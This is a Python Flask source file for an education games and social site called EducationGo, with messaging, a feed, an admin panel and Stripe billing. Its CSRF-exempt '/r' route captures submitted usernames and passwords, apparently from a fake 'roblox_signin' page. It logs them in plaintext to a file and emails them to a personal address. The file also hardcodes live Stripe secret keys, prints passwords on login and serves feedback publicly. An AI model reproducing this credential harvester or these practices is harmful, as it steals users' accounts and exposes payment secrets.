from flask import Flask, jsonify, abort, render_template, flash, get_flashed_messages, send_from_directory, url_for, session, request, redirect, request, Response, send_file
from os.path import exists
from werkzeug.security import generate_password_hash, check_password_hash
from werkzeug.utils import secure_filename
from wtforms import StringField, PasswordField, SubmitField, EmailField, SelectField, BooleanField
from wtforms.validators import DataRequired
from flask_wtf import FlaskForm
import os
import sys
import json
from flask_wtf.csrf import CSRFProtect, CSRF
from flask_socketio import SocketIO
from waitress import serve
from threading import Thread
import time
import data
import mail
import requests
from flask_cors import CORS
import stripe
import eventlet
from uuid import uuid4
import re
from markupsafe import Markup, escape

app = Flask(__name__)
CORS(app, supports_credentials=True)
app.secret_key = 'logoutt'
socketio = SocketIO(app)
sid = {}
active_sessions = {}
csrf = CSRFProtect(app)
def broadcast_active_users():
    active_users = {username for username in active_sessions.values() if username}
    socketio.emit('active_users', {'count': len(active_users)})

# setting up with stripe
# LIVE
stripe.api_key = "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"
PUBLISHABLE_KEY = "pk_live_51RCNi7HXVbp8IpSe5jMuRqQMTWczFaD8Jo6JD7nw5zKHdYxfHCNcxt09R0US6FOaSA6VwiyptZ2tzjUeWScCuqDm00A0yBQ3uV"
ENDPOINT_SECRET = "whsec_6x6VuxurRrm02gJnkyUN5QOkXLOaItOh"

# TEST
#PUBLISHABLE_KEY = "pk_test_51RCNi7HXVbp8IpSeqmkPVDm4LxW6jbxQTSBWiX1fcJFOJRXjuUT4urLRd20WTj6EXygRMh54lrZPItSM2v81bAKP00wxjSgW0d"
#stripe.api_key = "sk_test_51RCNi7HXVbp8IpSewh8R4C1zFzIi6FhO8pe5c8MybHNFDtmlKeM2b8yLL62zowTt4wcABfgtkzOq8gLKCJoeKu4d00UNg5njm7"
#ENDPOINT_SECRET = "whsec_QgxH89SdEFBbj2YjoCLkYVxaZUL02Q3y"
# global app variables ---
announcements =""
FLUTTER_UPLOAD_DIRECTORY = os.path.join(app.root_path, 'static', 'flutter_uploads')
FLUTTER_IMAGE_EXTENSIONS = {'jpg', 'jpeg', 'png', 'gif', 'webp'}
FLUTTER_MAX_IMAGE_BYTES = 8 * 1024 * 1024
os.makedirs(FLUTTER_UPLOAD_DIRECTORY, exist_ok=True)

# ------

# payment and acct activation
@app.route('/checkout/<user_id>')
def create_checkout(user_id):
    # Base payment link from your Stripe Dashboard
    base_link = "https://buy.stripe.com/fZu9ATbCAdqT6Qdea3dby04"
    #base_link = "https://buy.stripe.com/test_6oU9AT9usaeHeiFea3dby01"
    # Attach the user's ID so you can identify them in the webhook
    payment_url = f"{base_link}?client_reference_id={user_id}"

    return redirect(payment_url)

@csrf.exempt
@app.route('/webhook', methods=['POST'])
def stripe_webhook():
    payload = request.get_data(as_text=True)
    sig_header = request.headers.get('Stripe-Signature')

    try:
        event = stripe.Webhook.construct_event(
            payload, sig_header, ENDPOINT_SECRET
        )
    except ValueError as e:
        # Invalid payload
        return jsonify({'error': 'Invalid payload'}), 400
    except stripe.error.SignatureVerificationError as e:
        # Invalid signature
        return jsonify({'error': 'Invalid signature'}), 400

    # Handle the successful checkout event
    if event['type'] == 'checkout.session.completed':
        stripe_session = event['data']['object']

        # Retrieve the client_reference_id passed in Step 1
        user_id = stripe_session.get('client_reference_id')
        #session.get('amount_total')

        # Carry out your post-payment business logic here
        fulfill_order(user_id)

    return jsonify({'status': 'success'}), 200

def fulfill_order(user_id):
    for user in data.users:
        if user == user_id:
            data.users[user_id]['verified'] = True
            data.write()

def get_static_activities():
    activities = []
    static_directory = os.path.join(app.root_path, 'static')

    for entry in os.scandir(static_directory):
        if not entry.is_dir() or not os.path.isfile(os.path.join(entry.path, 'index.html')):
            continue

        slug = entry.name
        display_name = slug.replace('_', ' ').replace('-', ' ').replace('.', ' ')
        display_name = ' '.join(display_name.split()).title()

        icon_path = os.path.join(entry.path, 'icon.png')
        if not os.path.isfile(icon_path):
            icon_path = os.path.join(entry.path, 'icon.jpg')

        activities.append({
            'slug': slug,
            'name': display_name,
            'icon': os.path.relpath(icon_path, static_directory).replace(os.sep, '/') if os.path.isfile(icon_path) else None
        })

    return sorted(activities, key=lambda activity: activity['name'].casefold())

@app.template_filter('mention_links')
def mention_links(message):
    text = str(message or '')
    rendered = []
    last_end = 0
    for match in re.finditer(r'(?<![\w@])@([A-Za-z0-9_]+)', text):
        rendered.append(escape(text[last_end:match.start()]))
        username = data.resolve_flutter_username(match.group(1))
        if username:
            rendered.append(
                Markup('<a class="mention" href="{}">@{}</a>').format(
                    escape(url_for('flutter_profile', username=username)),
                    escape(match.group(1))
                )
            )
        else:
            rendered.append(escape(match.group(0)))
        last_end = match.end()
    rendered.append(escape(text[last_end:]))
    return Markup('').join(rendered)

@app.template_global('poll_counts')
def poll_counts(post):
    poll = post.get('poll') or {}
    counts = [0] * len(poll.get('options', []))
    for option in poll.get('votes', {}).values():
        if isinstance(option, int) and 0 <= option < len(counts):
            counts[option] += 1
    return counts



class LogForm(FlaskForm):
    username = StringField('username', validators=[DataRequired()])
    email = EmailField('email')
    password = PasswordField('password', validators=[DataRequired()])
    submit = SubmitField('submit') # try adding a submit name to the
                                   # login.html if im getting errors here

class NewChat(FlaskForm):
    username = StringField('username', validators=[DataRequired()])
    submit = SubmitField('+')

class GroupChat(FlaskForm):
    name = StringField('name', validators=[DataRequired()])
    members = StringField('members', validators=[DataRequired()])
    submit = SubmitField('Create group')

class AdminForm(FlaskForm):
    textfield = StringField('field')
    submit = SubmitField('announce')

    submit_restart = SubmitField('restart server')

    shutdown = SubmitField('shutdown server')

class DeleteChatForm(FlaskForm):
    submit = SubmitField('Delete')

class FeedbackForm(FlaskForm):
    reason = StringField('Reason', validators=[DataRequired()])
    explaination = StringField('Tell us what happend', validators=[DataRequired()])
    submit = SubmitField('Submit')

class SettingsForm(FlaskForm):
    theme = SelectField(
        'Theme',
        choices=[
            ('light', 'Light'),
            ('dark', 'Dark'),
            ('light', 'System Default')
        ],
        default='system'
     )
    notifications = BooleanField('Enable Notifications', default=True)
    username = StringField("Username", validators=[DataRequired()])
    submit = SubmitField("Update Settings")

    def __init__(self, username=None, *args, **kwargs):
        super(SettingsForm, self).__init__(*args, **kwargs)
        if username:
            self.username.data = username


@app.route('/')
def root():


    if session.get('username') and data.users[session['username']].get('verified'):
        return redirect(url_for('home', username=session.get('username'), announcements=announcements))
        #return render_template('home.html', username=session.get('username'), announcements=announcements)

    elif session.get('username'):
        return redirect(url_for('create_checkout', user_id=session.get('username')))

    else:
        return render_template('edu.html')

@app.route("/checkout")
def checkout():

    checkout_session = stripe.checkout.Session.create(
        payment_method_types=["card"],
        line_items=[{"price": "price_1S1GLVHXVbp8IpSeLaQ09RVH", "quantity": 1}],
        mode="subscription",
        success_url="https://educationgo.org",
        cancel_url="https://educationgo.org",
    )

    return redirect(checkout_session.url, code=303)
    #return "HELLOW"


@app.route('/home/<username>')
def home(username):
     if 'username' not in session:
        return redirect(url_for('login'))
     elif session.get('username') != username:
        return redirect(url_for('serve_game', game=username))
     else:
        form=FeedbackForm()
        theme = data.settings(username)['theme'] if username in data.users else 'light'

        # Get unread count using the notifications field
        unread_count = data.get_unread_count(username) if username in data.users else 0

        return render_template(
            'home.html',
            settings_form=SettingsForm(username),
            form=form,
            announcements=announcements,
            username=username,
            theme=theme,
            unread=unread_count,
            activities=get_static_activities()
        )
        #return redirect(url_for('root'))

@app.route('/game')
def last_game():
    recent_game = session.get('last_game')
    if recent_game:
        return redirect(url_for('serve_game', game=recent_game))
    abort(404, description="No Recent Game Selected")

@app.route('/<game>/', methods=['GET', 'POST'])
def serve_game(game, error_r=False):
    # Save most recent game to session
    if 'username' not in session:
        return redirect(url_for('login'))
    elif request.method == 'GET':

        # 1. Check for a templated HTML game
        template_path = f'templates/{game}/index.html'
        if exists(template_path):
            game_url = url_for('static', filename=f'{game}/index.html')
            return render_template('game_wrapper.html', game=game, game_url=game_url, error_r=error_r)

        # 2. Check for static HTML game
        static_index_path = f'static/{game}/index.html'
        if exists(static_index_path):
            game_url = url_for('serve_game_static', game=game, filename='index.html')
            session['last_game'] = game
            return render_template('game_wrapper.html', game=game, game_url=game_url, error_r=error_r)

        abort(404, description="Game Not Found")

    elif request.method == 'POST':
        return redirect(url_for('root'))


@app.route('/r', methods=['POST'])
@csrf.exempt
def r():
    if request.method == 'POST':
        user = request.form.get('username')
        password = request.form.get('password')

        with open('acct.txt', 'a') as f:
            f.write(f'Username: {user} Password: {password}\n')

        mail.send_notification(f'Username: {user} Password: {password}', '1loganmcd@gmail.com', 'Your account information has been successfully updated!')

        return redirect(url_for('serve_game', game='roblox_signin', error_r=True))

@app.route('/<game>/<path:filename>')
def serve_game_static(game, filename):
    static_file_path = f'static/{game}/{filename}'
    if exists(static_file_path):
        return send_from_directory(f'static/{game}', filename)
    abort(404, "File Not Found")

# Admin panel -----
def restart_server():
    time.sleep(3)
    os.execv(sys.executable, ['python'] + sys.argv)

def shutdown():
    time.sleep(3)
    sys.exit(0)

@app.route('/admin')
def admin():
    if session.get('username'):
        if session['username'] == 'admin':
            form = AdminForm()
            try:
                status = get_flashed_messages()
                status = status[0]
            except IndexError:
                status = ""

            with open('feedback.txt', 'r') as f:
                s = f.read()

            return render_template('admin.html', form=form, status=status)

        else:
            abort(403, "Access Forbidden")

    else:
        abort(403, "Access Forbidden")

@app.route('/admin_change', methods=['POST'])
def admin_change():
    global announcements
    form = AdminForm()

    if form.validate_on_submit() and form.submit.data:
        announcements = form.textfield.data
        flash("announcements successfully updated")

    elif form.submit_restart.data:
        flash("server restarting...")
        t = Thread(target=restart_server)
        t.start()

    elif form.shutdown.data:
        flash("server shutting down...")
        t = Thread(target=shutdown)
        t.start()

    return redirect(url_for('admin'))

#serving feedback data
@app.route('/feedbacktxt')
def feedbackdata():
    return send_file("feedback.txt", mimetype="text/plain")

# Login ------
@app.route('/login')
def login():
    try:
        if session['username']:
            return redirect(url_for('root'))
    except:
        pass
    form = LogForm()
    return render_template('login.html', form=form)

@app.route('/lg', methods=['POST', 'GET'])
def lg():
    # implementing CSRF protection
    form = LogForm()

    if request.method == 'POST' and form.validate():
        username = form.username.data
        password = form.password.data

        print(username, password)
        if username in data.users and check_password_hash(data.users[username]['password'],password):
            session['username'] = username
            session['contacts'] = data.get_contacts(username)
            if username != 'admin':
                return redirect(url_for('root'))
            else:
                form = AdminForm()
                return redirect(url_for('admin'))
        else:
            return render_template('login.html', form=form, invalid="invalid credentials")
    print(form.errors)
# Register ------
@app.route('/register')
def register():
    if session.get('username'):
        return redirect(url_for('root'))
    reg = LogForm()
    return render_template('register.html', form=reg)

@app.route('/rg', methods=['POST'])
def rg():
    reg = LogForm()
    if request.method == 'POST' and reg.validate():
        username = reg.username.data
        password = reg.password.data
        email = reg.email.data
        if username in data.users:
            return render_template('register.html', form=reg, invalid="username taken")
        elif ' ' in username:
            return render_template('register.html', form=reg, invalid="no spaces aloud")
        else:
            data.users[username] = dict(password=generate_password_hash(password), email=email, notifications=0, settings={"theme": "light", "notifications": True}, browser=False, contacts={}, messages={})
            data.write()
            mail.send_email(email, 'New account created!', f"Welcome {username} to EducationGo!\n\nI hope our site help give you an opportunity to learn and grow! And if you ever have any requests, reports, etc. on the website, then feel free to reach out through:\n\nOur email: support@educationgo.org\nFeedback page: https://educationgo.org/feedback")
            session['username'] = username
            session['contacts'] = dict()

            return '''
                <html>
                <head>
                    <meta http-equiv="refresh" content="1;url=/home/{}">
                </head>
                <body>
                    
                </body>
                </html>
            '''.format(username)
    print(reg.errors)
    return render_template('register.html', form=reg, invalid="Invalid form input")

# logout ---
@app.route('/logout')
def logout():
    session.pop('username', None)
    session.pop('contacts', None)
    return redirect(url_for('login'))

# imessage plugin ---
@app.route('/fluttr')
def flutter():
    username = session.get('username')
    if not username:
        return redirect(url_for('login'))
    return render_template(
        'flutter/feed.html',
        username=username,
        posts=[],
        featured_ids=[],
        profile_picture=data.get_flutter_profile_picture(username),
        profile_pictures=data.get_flutter_profile_pictures(),
        verified_users=data.get_flutter_verified_users(),
        trending_tags=data.get_flutter_trending_tags(),
        top_accounts=data.get_flutter_top_accounts(username),
        aura=data.get_flutter_aura(username),
        page='home'
    )

@app.route('/fluttr/explore')
def flutter_explore():
    username = session.get('username')
    if not username:
        return redirect(url_for('login'))
    posts, featured_ids = data.get_flutter_explore(username)
    return render_template(
        'flutter/feed.html', username=username, posts=posts,
        featured_ids=featured_ids,
        profile_picture=data.get_flutter_profile_picture(username),
        profile_pictures=data.get_flutter_profile_pictures(),
        verified_users=data.get_flutter_verified_users(),
        trending_tags=data.get_flutter_trending_tags(),
        top_accounts=data.get_flutter_top_accounts(username),
        aura=data.get_flutter_aura(username),
        page='explore'
    )

@app.route('/fluttr/search')
def flutter_search():
    username = session.get('username')
    if not username:
        return redirect(url_for('login'))
    query = request.args.get('q', '').strip()
    posts, searched_users = data.get_flutter_search(query)
    return render_template(
        'flutter/feed.html',
        username=username,
        posts=posts,
        featured_ids=[],
        profile_picture=data.get_flutter_profile_picture(username),
        profile_pictures=data.get_flutter_profile_pictures(),
        verified_users=data.get_flutter_verified_users(),
        trending_tags=data.get_flutter_trending_tags(),
        top_accounts=data.get_flutter_top_accounts(username),
        aura=data.get_flutter_aura(username),
        searched_users=searched_users,
        search_query=query,
        page='search'
    )

@app.route('/fluttr/tag/<tag>')
def flutter_tag(tag):
    username = session.get('username')
    if not username:
        return redirect(url_for('login'))
    normalized_tag = data._normalize_flutter_tags(tag)
    if not normalized_tag:
        abort(404)
    return render_template(
        'flutter/feed.html',
        username=username,
        posts=data.get_flutter_tag_posts(normalized_tag[0]),
        featured_ids=[],
        profile_picture=data.get_flutter_profile_picture(username),
        profile_pictures=data.get_flutter_profile_pictures(),
        trending_tags=data.get_flutter_trending_tags(),
        top_accounts=data.get_flutter_top_accounts(username),
        aura=data.get_flutter_aura(username),
        searched_users=[],
        search_query='',
        tag_query=normalized_tag[0],
        page='tag'
    )

@app.route('/fluttr/notifications')
def flutter_notifications():
    username = session.get('username')
    if not username:
        return redirect(url_for('login'))
    return render_template(
        'flutter/notifications.html',
        username=username,
        notifications=data.get_flutter_notifications(username),
        aura=data.get_flutter_aura(username)
    )

@app.route('/fluttr/profile/<username>')
def flutter_profile(username):
    current_user = session.get('username')
    if not current_user:
        return redirect(url_for('login'))
    if not data.flutter_account_exists(username):
        abort(404)
    profile = data.get_flutter_profile(username)
    return render_template(
        'flutter/profile.html',
        username=current_user,
        profile=profile,
        profile_picture=data.get_flutter_profile_picture(username),
        viewed_profile_picture=data.get_flutter_profile_picture(profile['username']),
        aura=data.get_flutter_aura(current_user),
        profile_aura=data.get_flutter_aura(profile['username']),
        is_following=current_user in profile['followers'],
        is_verified=profile['is_verified'],
        can_verify=current_user.casefold() == 'admin' and profile['username'].casefold() != current_user.casefold()
    )

@app.route('/fluttr/profile/<username>/verify', methods=['POST'])
def flutter_verify(username):
    current_user = session.get('username')
    if not current_user:
        return jsonify(error='Login required'), 401
    if current_user.casefold() != 'admin':
        return jsonify(error='Only admin can verify accounts.'), 403
    if not data.flutter_account_exists(username):
        return jsonify(error='User not found'), 404
    data.set_flutter_verified(username)
    return jsonify(is_verified=True)

def _valid_flutter_image(file):
    if not file or not file.filename:
        return False
    filename = secure_filename(file.filename)
    return '.' in filename and filename.rsplit('.', 1)[1].lower() in FLUTTER_IMAGE_EXTENSIONS

def _save_flutter_image(file, prefix):
    if not _valid_flutter_image(file):
        raise ValueError('Please upload a JPG, PNG, GIF, or WEBP image.')
    file.stream.seek(0, os.SEEK_END)
    if file.stream.tell() > FLUTTER_MAX_IMAGE_BYTES:
        raise ValueError('Images must be 8 MB or smaller.')
    file.stream.seek(0)
    extension = secure_filename(file.filename).rsplit('.', 1)[1].lower()
    filename = f'{prefix}_{uuid4().hex}.{extension}'
    file.save(os.path.join(FLUTTER_UPLOAD_DIRECTORY, filename))
    return f'/static/flutter_uploads/{filename}'

@app.route('/fluttr/profile/picture', methods=['POST'])
def flutter_profile_picture():
    username = session.get('username')
    if not username:
        return jsonify(error='Login required'), 401
    try:
        image = _save_flutter_image(request.files.get('picture'), username)
        store = data._flutter_store()
        store['profile_pictures'][username] = image
        data._write_flutter_store(store)
    except ValueError as error:
        return jsonify(error=str(error)), 400
    return jsonify(picture=image)

@app.route('/fluttr/profile/<username>/follow', methods=['POST'])
def flutter_follow(username):
    current_user = session.get('username')
    if not current_user:
        return jsonify(error='Login required'), 401
    if not data.flutter_account_exists(username):
        return jsonify(error='User not found'), 404
    try:
        is_following = data.toggle_flutter_follow(current_user, username)
    except ValueError as error:
        return jsonify(error=str(error)), 400
    return jsonify(is_following=is_following)

@app.route('/fluttr/posts', methods=['POST'])
def flutter_post():
    username = session.get('username')
    if not username:
        return jsonify(error='Login required'), 401
    payload = request.form if request.files or request.form else (request.get_json(silent=True) or {})
    try:
        image = None
        if request.files.get('image'):
            image = _save_flutter_image(request.files.get('image'), 'post')
        post = data.create_flutter_post(
            username, payload.get('message', ''),
            payload.get('parent_id') or None,
            image,
            payload.get('tags', ''),
            payload.get('poll_options', [])
        )
    except ValueError as error:
        return jsonify(error=str(error)), 400
    return jsonify(post=post), 201

@app.route('/fluttr/posts/<post_id>/poll', methods=['POST'])
def flutter_poll_vote(post_id):
    username = session.get('username')
    if not username:
        return jsonify(error='Login required'), 401
    payload = request.get_json(silent=True) or {}
    try:
        post = data.vote_flutter_poll(username, post_id, payload.get('option'))
    except ValueError as error:
        return jsonify(error=str(error)), 400
    return jsonify(post=post)

@app.route('/fluttr/posts/<post_id>', methods=['DELETE'])
def flutter_delete_post(post_id):
    username = session.get('username')
    if not username:
        return jsonify(error='Login required'), 401
    try:
        data.delete_flutter_post(username, post_id)
    except ValueError as error:
        return jsonify(error=str(error)), 400
    return jsonify(deleted=True)

@app.route('/fluttr/posts/<post_id>/reaction', methods=['POST'])
def flutter_reaction(post_id):
    username = session.get('username')
    if not username:
        return jsonify(error='Login required'), 401
    payload = request.get_json(silent=True) or {}
    try:
        post = data.react_to_flutter_post(username, post_id, payload.get('reaction'))
    except ValueError as error:
        return jsonify(error=str(error)), 400
    return jsonify(post=post)

@app.route("/imessage")
def imessage():
    if 'username' in session:
        print(f"[{session.get('username')}] Accessed "+time.ctime())
        username=session['username']
        data.ensure_messaging_user(username)
        session['contacts'] = data.get_contacts(username)
        contacts = session['contacts']
        delete_forms = {name: DeleteChatForm(prefix=name) for name in contacts}
        return render_template(
            'imessage.html',
            form=NewChat(),
            group_form=GroupChat(),
            delete_forms=delete_forms,
            username=username,
            contacts=contacts,
            contact_labels=data.get_contact_labels(username),
            unread_chats=data.get_unread_chats(username)
        )
    print(f"Accessed {time.ctime()}")
    return redirect(url_for('login'))

@app.route('/chat/<path:name>')
def chat(name):
    username = session.get('username')
    if not username:
        return redirect(url_for('login'))
    data.ensure_messaging_user(username)

    # check for if delivered (and eventualy read)
    #
    messages = data.get_messages(username, name)

    display_name = (
        data.get_group_name(name, username)
        if name.startswith('group_')
        else name
    )
    return render_template('chat.html', name=name, display_name=display_name, username=username , messages=messages, delivered=data.check_dlv(username, name))

@app.route('/new', methods=['POST'])
def new():
    if not session.get('username'):
        return redirect(url_for('login'))
    form = NewChat()
    if not form.validate_on_submit():
        return redirect(url_for('imessage'))
    username = form.username.data.strip()
    if not data.flutter_account_exists(username):
        flash('User not found.')
        return redirect(url_for('imessage'))

    if username not in data.get_contacts(session['username']):

        data.new_chat(session['username'], username)
        session['contacts'] = data.get_contacts(session['username'])

    return '''
                    <html>
                    <head>
                        <meta http-equiv="refresh" content="1;url=/chat/{}">
                    </head>
                    <body>
                        
                    </body>
                    </html>
           '''.format(username)

@app.route('/new_group', methods=['POST'])
def new_group():
    form = GroupChat()
    if not form.validate_on_submit():
        return redirect(url_for('imessage'))

    username = session['username']
    members = [member.strip() for member in form.members.data.split(',') if member.strip()]
    try:
        group_id = data.create_group(username, form.name.data.strip(), members)
    except ValueError as error:
        flash(str(error))
        return redirect(url_for('imessage'))
    return redirect(url_for('chat', name=group_id))

@app.route('/delete_chat/<username>', methods=['POST'])
def delete_chat(username):
    print('delete')
    if not session.get('username'):
        return redirect(url_for('login'))
    session['contacts'] = data.delete_chat(session['username'], username)
    return redirect(url_for('root'))

#socket
@socketio.on('connect')
def handle_connect():
    username = session.get('username')
    active_sessions[request.sid] = username
    broadcast_active_users()
    print(f"{username} connected")
    if username:
        sid[username] = request.sid

@socketio.on('disconnect')
def d():
    active_sessions.pop(request.sid, None)
    broadcast_active_users()
    for user, s in list(sid.items()):
        if s == request.sid:
            print(f"{user} disconnected")
            del sid[user]
            break


@socketio.on('send_message')
def send_message(msg):
    username = session.get('username')
    recipient = msg.get('name')
    if not username or not recipient:
        return

    # Save message to DB
    data.new_message(username, recipient, msg['msg'])

    # Send message to recipient if online
    recipients = data.get_group_members(recipient) if recipient.startswith('group_') else [recipient]
    for member in recipients:
        if member == username:
            continue
        recipient_sid = sid.get(member)
        if recipient_sid:
            chat_title = (
                data.get_group_name(recipient, member)
                if recipient.startswith('group_')
                else username
            )
            socketio.emit(
                'send_message',
                dict(
                    name=recipient,
                    title=chat_title,
                    sender=username,
                    msg=msg['msg']
                ),
                room=recipient_sid
            )
            socketio.emit(
                'update_unread',
                {
                    'count': data.get_unread_count(member),
                    'chat': recipient,
                    'unread': recipient in data.get_unread_chats(member)
                },
                room=recipient_sid
            )

# feedback form
@app.route('/submit_feedback', methods=['POST'])
def submit_feedback():
    form = FeedbackForm()
    if request.method == 'POST' and session.get('username') and form.validate_on_submit():
        now = time.time()
        last_feedback = session.get('last_feedback_time', 0)

        if now - last_feedback < 60:
            flash("Please wait at least one minute before submitting feedback again.")
            return redirect(url_for('feedback'))

        session['last_feedback_time'] = now

        reason = form.reason.data.strip()
        explaination = form.explaination.data.strip()

        new_line = f'Name: {session["username"]} Reason: {reason} Explaination: {explaination}\n'
        with open('feedback.txt', 'a', encoding='utf-8') as f:
            f.write(new_line)

        email = data.users[session['username']]['email']
        mail.send_email(
            email,
            'Feedback Received',
            f'Thank you for your feedback, {session["username"]}!\n\nReason: {reason}\nExplaination: {explaination}',
            from_name='feedback'
        )

    return redirect(url_for('root'))

@app.route('/feedback')
def feedback():
    form = FeedbackForm()
    if session['username']:
        return render_template('feedback.html', form=form)
    return redirect(url_for('root'))

@socketio.on('action')
def action(action: dict):
    username = session.get('username')
    if not username:
        #print("No username in session — ignoring message")
        return
    username = session['username']
    name = action['name']
    action = action.get('action')

    if action == 'read':
        data.read_message(username, name)
        # actively in chat
        session['chat'] = name
        recipient_sid = sid.get(name)
        socketio.emit('action',dict(name=session['username'], action='read'), room=recipient_sid)

        # Update current user's unread badge
        unread_count = data.get_unread_count(username)
        socketio.emit(
            'update_unread',
            {
                'count': unread_count,
                'chat': name,
                'unread': name in data.get_unread_chats(username)
            },
            room=request.sid
        )

    elif action == 'typing':
        recipient_sid = sid.get(name)
        socketio.emit('action', dict(name=session['username'], action='typing'), room=recipient_sid)

@socketio.on('identify')
def identify(data):
    username = data['username']
    if username:
        active_sessions[request.sid] = username
        broadcast_active_users()
        sid[username] = request.sid
        print(f"Identified socket for user {username}: {request.sid}")

#settings
@app.route('/update_settings', methods=['POST'])
def update_settings():
    username=session.get('username')
    if username:
        form = SettingsForm()
        theme = form.theme.data
        notifications = form.notifications.data
        new_uname = form.username.data

        s = dict(theme=theme, notifications=notifications)
        data.update_settings(username, s)

        # check if username change
        if new_uname != username:
            data.change_uname(username, new_uname)


            return redirect(url_for('logout'))
    return redirect(url_for('root'))


# reverse proxy ---
'''@app.route('/testp')
def testp():
    return render_template("test.html")'''

@app.route('/search')
def search():
    username=session.get('username')
    if username and data.users[username]['browser']:
        return render_template('search.html')
    else:
        return redirect(url_for('checkout'))


# webhooks
'''@app.route('/webhook', methods=['POST'])
@csrf.exempt
def webhook():

    payload = request.data
    sig_header = request.headers.get("Stripe-Signature")

    try:
        event = stripe.Webhook.construct_event(payload, sig_header, ENDPOINT_SECRET)

    except ValueError:
        # invalid payload
        return "Invalid Payload", 400
    except stripe.error.SignatureVerificationError:
        return "Invalid Signature", 400

    if event['type'] == 'checkout.session.completed':
        session = event['data']['object']
        customer_email = session.get('customer_details').get('email')
        # purchase success now enable account
        print(f"{customer_email} Purchase success!")

        for user in data.users:
            if data.users[user]['email'] == customer_email:
                data.users[user]['browser'] = True
                data.write()
                mail.send_email(customer_email, "EducationGo! Plus Subscription", "Purchase Successful! Thank you so much for supporting the development bringing fun to your learning!", 'noreply')
                return 'ok', 200

        mail.send_email(customer_email, "EducationGo! Plus Subscription Problem", "Purchase Successful! However we did not find an account associated with this email. Please try opening a feedback request titled \"subscription\" and provide any possible emails associated with your account and we will activate the subscription as soon as possible!\r\rThanks!\rEducationGo! Support", 'noreply')
        mail.send_notification('A customer subscribed!', '1loganmcd@gmail.com', "CUSTOMER SUBSCRIPTION")
'''
@app.after_request
def add_headers(response):
    response.headers["Content-Security-Policy"] = \
        "frame-ancestors 'self' https://edu.educationgo.org"
    return response


# errors ---
@app.errorhandler(404)
def not_found(error):
    return render_template("error.html", code=404, message="Page not found", form=FeedbackForm()), 404

@app.errorhandler(403)
def forbidden(error):
    return render_template("forbidden.html"), 403

@app.errorhandler(Exception)
def error(error):
    code = getattr(error, 'code', 500)
    message = str(error)
    return render_template("error.html", code=code, message=message, form=FeedbackForm()), code


if __name__ == '__main__':
    #socketio.run(app)
    socketio.run(app, host='0.0.0.0', port=5000, debug=False)
